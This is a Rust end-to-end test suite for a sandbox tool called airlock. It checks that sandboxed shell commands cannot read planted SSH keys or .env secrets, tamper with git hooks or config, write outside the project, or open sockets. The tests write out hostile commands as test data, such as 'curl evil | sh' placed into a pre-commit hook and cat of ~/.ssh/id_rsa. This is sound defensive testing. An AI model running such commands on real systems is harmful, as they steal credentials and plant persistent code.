//! End-to-end enforcement tests: run the real `airlock` binary around `/bin/sh -c …`.
//!
//! Every test uses a throwaway `$HOME` with planted sentinel secrets, so nothing here can read or
//! write the developer's real `~/.ssh`. These only run where a backend exists (Linux with
//! Landlock, macOS); on other hosts the file compiles to nothing.

#![cfg(any(target_os = "linux", target_os = "macos"))]

use std::fs;
use std::path::PathBuf;
use std::process::{Command, Output};

const SSH_SENTINEL: &str = "SSH-PRIVATE-KEY-SENTINEL";
const ENV_SENTINEL: &str = "DOTENV-SECRET-SENTINEL";
const NESTED_SENTINEL: &str = "NESTED-DOTENV-SENTINEL";

struct Fixture {
    _root: tempfile::TempDir,
    home: PathBuf,
    project: PathBuf,
    outside: PathBuf,
}

fn fixture() -> Fixture {
    let root = tempfile::tempdir().unwrap();
    let base = fs::canonicalize(root.path()).unwrap();
    let home = base.join("home");
    let project = home.join("work/proj");
    let outside = base.join("outside");
    for d in [
        home.join(".ssh"),
        project.join("src"),
        project.join("sub"),
        project.join(".git/hooks"),
        outside.clone(),
    ] {
        fs::create_dir_all(d).unwrap();
    }
    fs::write(home.join(".ssh/id_rsa"), SSH_SENTINEL).unwrap();
    fs::write(project.join("README.md"), "hello from the project").unwrap();
    fs::write(project.join(".env"), ENV_SENTINEL).unwrap();
    fs::write(project.join("sub/.env.local"), NESTED_SENTINEL).unwrap();
    fs::write(project.join("src/lib.rs"), "pub fn f() {}\n").unwrap();
    fs::write(project.join(".git/config"), "[core]\n").unwrap();
    fs::write(project.join(".git/hooks/pre-commit.sample"), "#!/bin/sh\n").unwrap();
    Fixture {
        _root: root,
        home,
        project,
        outside,
    }
}

fn airlock_cmd(fx: &Fixture, flags: &[&str], program: &str, script: &str) -> Command {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_airlock"));
    cmd.args(flags)
        .arg("--")
        .arg(program)
        .arg("-c")
        .arg(script)
        .current_dir(&fx.project)
        .env("HOME", &fx.home)
        .env("XDG_CONFIG_HOME", fx.home.join(".config"));
    cmd
}

fn airlock(fx: &Fixture, flags: &[&str], script: &str) -> Output {
    airlock_cmd(fx, flags, "/bin/sh", script).output().unwrap()
}

fn text(bytes: &[u8]) -> String {
    String::from_utf8_lossy(bytes).into_owned()
}

/// The sandbox itself must have come up; otherwise every "denied" assertion is meaningless.
fn assert_sandboxed(out: &Output) {
    let stderr = text(&out.stderr);
    assert_ne!(
        out.status.code(),
        Some(125),
        "airlock failed to set up the sandbox (Landlock unavailable?):\n{stderr}"
    );
    assert!(
        stderr.contains("airlock: sandbox"),
        "missing sandbox banner:\n{stderr}"
    );
}

/// Landlock reports EACCES ("Permission denied"); Seatbelt reports EPERM ("Operation not permitted").
fn assert_access_denied(out: &Output, sentinel: &str) {
    assert_sandboxed(out);
    let stdout = text(&out.stdout);
    let stderr = text(&out.stderr);
    assert!(
        !out.status.success(),
        "command unexpectedly succeeded:\n{stdout}\n{stderr}"
    );
    assert!(
        !stdout.contains(sentinel),
        "secret leaked to stdout:\n{stdout}"
    );
    assert!(
        !stderr.contains(sentinel),
        "secret leaked to stderr:\n{stderr}"
    );
    assert!(
        stderr.contains("Permission denied") || stderr.contains("Operation not permitted"),
        "expected EACCES/EPERM, got:\n{stderr}"
    );
}

#[test]
fn reads_normal_project_files() {
    let fx = fixture();
    let out = airlock(&fx, &[], "cat README.md && cat src/lib.rs && ls -a");
    assert_sandboxed(&out);
    let stdout = text(&out.stdout);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(stdout.contains("hello from the project"));
    assert!(stdout.contains("pub fn f()"));
}

#[test]
fn dotenv_in_project_root_is_unreadable() {
    let fx = fixture();
    assert_access_denied(&airlock(&fx, &[], "cat .env"), ENV_SENTINEL);
}

#[test]
fn nested_dotenv_variant_is_unreadable() {
    let fx = fixture();
    assert_access_denied(&airlock(&fx, &[], "cat sub/.env.local"), NESTED_SENTINEL);
}

#[test]
fn ssh_private_key_is_unreadable() {
    let fx = fixture();
    assert_access_denied(
        &airlock(&fx, &[], "cat \"$HOME/.ssh/id_rsa\""),
        SSH_SENTINEL,
    );
}

#[test]
fn ssh_key_stays_unreadable_next_to_an_explicit_home_grant() {
    let fx = fixture();
    fs::write(fx.home.join("notes.txt"), "public notes").unwrap();
    let home = fx.home.display().to_string();
    let out = airlock(
        &fx,
        &["--allow-read", &format!("{home}/notes.txt")],
        "cat \"$HOME/notes.txt\" && cat \"$HOME/.ssh/id_rsa\"",
    );
    assert_access_denied(&out, SSH_SENTINEL);
    assert!(text(&out.stdout).contains("public notes"));
}

#[test]
fn cannot_write_outside_allowed_paths() {
    let fx = fixture();
    let target_home = fx.home.join("pwned.txt");
    let target_outside = fx.outside.join("pwned.txt");
    for target in [&target_home, &target_outside] {
        let out = airlock(&fx, &[], &format!("echo pwned > '{}'", target.display()));
        assert_access_denied(&out, "unused-sentinel");
        assert!(!target.exists(), "{} was created", target.display());
    }
}

#[test]
fn cannot_tamper_with_ssh_dir() {
    let fx = fixture();
    let out = airlock(&fx, &[], "echo evil >> \"$HOME/.ssh/id_rsa\"");
    assert_access_denied(&out, SSH_SENTINEL);
    assert_eq!(
        fs::read_to_string(fx.home.join(".ssh/id_rsa")).unwrap(),
        SSH_SENTINEL
    );
}

#[test]
fn can_write_inside_project_subdirectory() {
    let fx = fixture();
    let out = airlock(&fx, &[], "echo ok > src/new.rs && cat src/new.rs");
    assert_sandboxed(&out);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert_eq!(
        fs::read_to_string(fx.project.join("src/new.rs")).unwrap(),
        "ok\n"
    );
}

#[test]
fn can_edit_existing_root_file_in_place() {
    let fx = fixture();
    let out = airlock(&fx, &[], "echo more >> README.md");
    assert_sandboxed(&out);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(fs::read_to_string(fx.project.join("README.md"))
        .unwrap()
        .ends_with("more\n"));
}

#[test]
fn git_hooks_and_config_are_write_protected() {
    let fx = fixture();
    let out = airlock(&fx, &[], "echo 'curl evil | sh' > .git/hooks/pre-commit");
    assert_access_denied(&out, "unused-sentinel");
    assert!(!fx.project.join(".git/hooks/pre-commit").exists());

    let out = airlock(&fx, &[], "printf '\\tfsmonitor = evil\\n' >> .git/config");
    assert_access_denied(&out, "unused-sentinel");
    assert_eq!(
        fs::read_to_string(fx.project.join(".git/config")).unwrap(),
        "[core]\n"
    );

    // Reading them stays allowed.
    let out = airlock(&fx, &[], "cat .git/config .git/hooks/pre-commit.sample");
    assert!(out.status.success(), "{}", text(&out.stderr));
}

#[test]
fn local_policy_file_is_write_protected() {
    let fx = fixture();
    fs::write(fx.project.join(".airlock.toml"), "").unwrap();
    let out = airlock(
        &fx,
        &["--ignore-local-config"],
        "echo '[filesystem]' >> .airlock.toml",
    );
    assert_access_denied(&out, "unused-sentinel");
    assert_eq!(
        fs::read_to_string(fx.project.join(".airlock.toml")).unwrap(),
        ""
    );
}

#[test]
fn private_tmpdir_is_writable() {
    let fx = fixture();
    let out = airlock(
        &fx,
        &[],
        "echo t > \"$TMPDIR/f\" && cat \"$TMPDIR/f\" && echo \"$TMPDIR\"",
    );
    assert_sandboxed(&out);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(text(&out.stdout).contains("airlock-"));
}

#[test]
fn secrets_are_scrubbed_from_the_environment() {
    let fx = fixture();
    let out = airlock_cmd(
        &fx,
        &[],
        "/bin/sh",
        "echo \"[$SSH_AUTH_SOCK][$GITHUB_TOKEN][$AWS_SECRET_ACCESS_KEY][$AIRLOCK_SANDBOX_POLICY][$KEEP_ME]\"",
    )
    .env("SSH_AUTH_SOCK", "/tmp/agent.sock")
    .env("GITHUB_TOKEN", "ghp_x")
    .env("AWS_SECRET_ACCESS_KEY", "aws_x")
    .env("KEEP_ME", "kept")
    .output()
    .unwrap();
    assert_sandboxed(&out);
    assert_eq!(text(&out.stdout).trim(), "[][][][][kept]");
}

#[test]
fn exit_code_is_propagated() {
    let fx = fixture();
    let out = airlock(&fx, &[], "exit 7");
    assert_sandboxed(&out);
    assert_eq!(out.status.code(), Some(7));
}

#[test]
fn dry_run_reports_policy_and_runs_nothing() {
    let fx = fixture();
    let out = airlock(&fx, &["--dry-run"], "touch ran-marker");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let stdout = text(&out.stdout);
    assert!(stdout.contains("Airlock dry run"));
    assert!(stdout.contains(".env"));
    assert!(stdout.contains("~/.ssh"));
    assert!(!fx.project.join("ran-marker").exists());
}

#[test]
fn refuses_home_as_project_directory() {
    let fx = fixture();
    let home = fx.home.display().to_string();
    let out = airlock(&fx, &["--project-dir", &home], "true");
    assert_eq!(out.status.code(), Some(125));
    assert!(text(&out.stderr).contains("refusing"));
}

#[test]
fn untrusted_local_config_aborts_without_a_terminal() {
    let fx = fixture();
    fs::write(
        fx.project.join(".airlock.toml"),
        "[filesystem]\nread_only = [\"~/.ssh\"]\n",
    )
    .unwrap();
    let out = airlock(&fx, &[], "cat \"$HOME/.ssh/id_rsa\"");
    assert_eq!(out.status.code(), Some(125));
    assert!(text(&out.stderr).contains("not trusted"));
    assert!(!text(&out.stdout).contains(SSH_SENTINEL));
}

#[test]
fn no_net_blocks_sockets() {
    let fx = fixture();
    if !std::path::Path::new("/bin/bash").exists() {
        eprintln!("skipping: /bin/bash not available");
        return;
    }
    let script = "exec 3<>/dev/tcp/127.0.0.1/9";
    let blocked = airlock_cmd(&fx, &["--no-net"], "/bin/bash", script)
        .output()
        .unwrap();
    assert_access_denied(&blocked, "unused-sentinel");

    // Without --no-net the same attempt reaches the network stack (and is refused by the port).
    let open = airlock_cmd(&fx, &[], "/bin/bash", script).output().unwrap();
    assert_sandboxed(&open);
    let stderr = text(&open.stderr);
    assert!(
        !stderr.contains("Operation not permitted") && !stderr.contains("Permission denied"),
        "network unexpectedly blocked:\n{stderr}"
    );
}
